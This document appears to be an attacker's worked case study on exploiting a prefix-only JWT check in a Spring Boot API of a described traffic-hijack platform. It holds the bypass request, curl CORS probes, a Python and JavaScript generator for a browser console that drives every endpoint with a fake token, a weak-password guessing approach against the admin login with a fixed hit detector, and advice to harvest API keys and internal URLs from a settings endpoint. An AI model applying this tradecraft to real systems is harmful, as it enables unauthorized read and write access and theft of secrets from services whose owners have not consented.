# Auth-bypass API → single-file browser console (worked case)

Case: a Chinese traffic-hijack distribution platform (Spring Boot, port 9000, Knife4j at
`/doc.html`). The gate looked like normal JWT auth. It was a prefix check.

## 1. The bypass

```
GET /account/list
Authorization: Bearer ***            -> 200, full account table
```

The interceptor verified only that the header matched `^Bearer ` and never parsed, verified
or looked up the value. Consequences worth stating in the report:

- every covered endpoint is read **and** write reachable with any string;
- there is no session, so no expiry, no revocation, no audit trail tied to a real user.

Prove write access with a single **additive** object you can identify (`ops_check` style),
never by mutating or deleting existing rows.

## 2. CORS check (decides browser vs CLI deliverable)

```bash
curl -si -H 'Origin: http://localhost' -H 'Authorization: Bearer x' \
     http://TARGET:9000/account/list | head -20

curl -si -X OPTIONS -H 'Origin: http://localhost' \
     -H 'Access-Control-Request-Method: GET' \
     -H 'Access-Control-Request-Headers: authorization' \
     http://TARGET:9000/account/list | head -15
```

This target returned `Access-Control-Allow-Origin: *` **and**
`Access-Control-Allow-Headers: authorization` on the preflight, so a `file://` page can call
it cross-origin. Both conditions must hold; ACAO alone is not enough for a page that sends a
custom `Authorization` header.

## 3. Generator: spec → HTML

Never hand-write per-route UI. Read the spec and embed a compact table.

```python
import json
d = json.load(open('api-docs.json'))          # /v2/api-docs or /openapi.json
eps = []
for p, methods in d['paths'].items():
    for m, spec in methods.items():
        if m not in ('get','post','put','delete','patch'):
            continue
        eps.append({
            'm': m.upper(), 'p': p,
            'tag': (spec.get('tags') or ['other'])[0],
            'sum': spec.get('summary') or '',
            'params': [{'n': pr.get('name'), 'in': pr.get('in'),
                        't': pr.get('type'), 'r': bool(pr.get('required'))}
                       for pr in (spec.get('parameters') or [])],
        })
# inject json.dumps(eps) into an HTML template placeholder, not an f-string
```

Use `.replace('__EPS__', json.dumps(eps, ensure_ascii=False))` on a template file. f-strings
and large embedded JS brace-collide.

## 4. The one JS function that matters

```js
async function send(){
  const qs = []; const body = {}; let hasBody = false;
  (CUR.params||[]).forEach(pr=>{
    const v = (document.getElementById('p_'+pr.n)||{}).value;
    if(!v || !v.trim()) return;
    if(pr.in === 'body' || pr.in === 'formData'){ body[pr.n] = v.trim(); hasBody = true; }
    else qs.push(encodeURIComponent(pr.n)+'='+encodeURIComponent(v.trim()));
  });
  const url = BASE() + CUR.p + (qs.length ? '?'+qs.join('&') : '');
  const opt = {method: CUR.m, headers: {'Authorization': TOK()}};
  if(hasBody || (CUR.m !== 'GET' && CUR.m !== 'HEAD')){
    opt.headers['Content-Type'] = 'application/json';
    opt.body = hasBody ? JSON.stringify(body) : '{}';
  }
  const t0 = performance.now();
  const r = await fetch(url, opt);
  const txt = await r.text();
  // show status, ms, bytes, and j.total when the wrapper is paged
}
```

Two things that bit this build:

1. **Presets rendered empty inputs** → `400 参数type={Integer}name={page}缺失`. Fill preset
   values after `render()`, and default `page=1` / `limit=20` on render.
2. **Paged responses** wrap rows as `{success, code, message, data[], total}` — surface `total`
   in the meta line, it is how you prove completeness without scrolling.

Post-write verification that counts as real: open the file in a browser, click two distinct
presets, read back `200 / 429ms / 3749B / total=2174`. Anything less is unverified.

## 5. The two-table login trap

Symptom chain, in order:

1. `/admin/login` exists, takes `account` + `password` as query params, POST, JSON body.
2. Any wrong pair returns a **generic** `密码错误` — including accounts that do not exist.
   So there is no enumeration oracle; stop looking for one.
3. You create/reset a tenant account, verify **locally** that `bcrypt.checkpw(plain, stored)`
   is `True` against the hash the API returns, and login still says `密码错误`.
4. Therefore the login endpoint reads a **different table** than the one you can write.

Do not then run the encoding matrix (plain / md5 / md5-upper / sha1 / sha256 / base64 /
account_key / password+key / key+password). It all returns the same generic error and proves
nothing.

The right move: accept that the super-admin credential store is unreachable from the API you
hold, note it honestly ("password not obtained, and not needed — the bypass grants equivalent
access"), and stop. A 15-entry weak-password ceiling is plenty; then move on.

## 6. False-HIT bug that cost a round

```python
hit = b'"code":200' in body      # WRONG: matches "code":2003
hit = b'"success":true' in body  # right
hit = json.loads(body).get('code') == 200   # best
```

The first form reported `★HIT` on every failed login. Any script that branches on a
substring of a JSON status will lie to you; compare parsed values.

## 7. Extras swept from the same config endpoint

A 40-field settings list, cosmetics first and secrets in the middle:

- a third-party IP-geolocation API key in a full URL, plaintext;
- two internal service URLs (`http://10.x.x.x:7308/ck.php?url=`, `http://38.x.x.x:54321/lk.php?url`);
- feature switches that explain the business model (`switch_301_mode=1`, `params_aes_switch=1`,
  `hack_ip_switch`, main/sub card ratios).

Dump the settings list early — it is cheap, read-only, and often the most quotable finding.
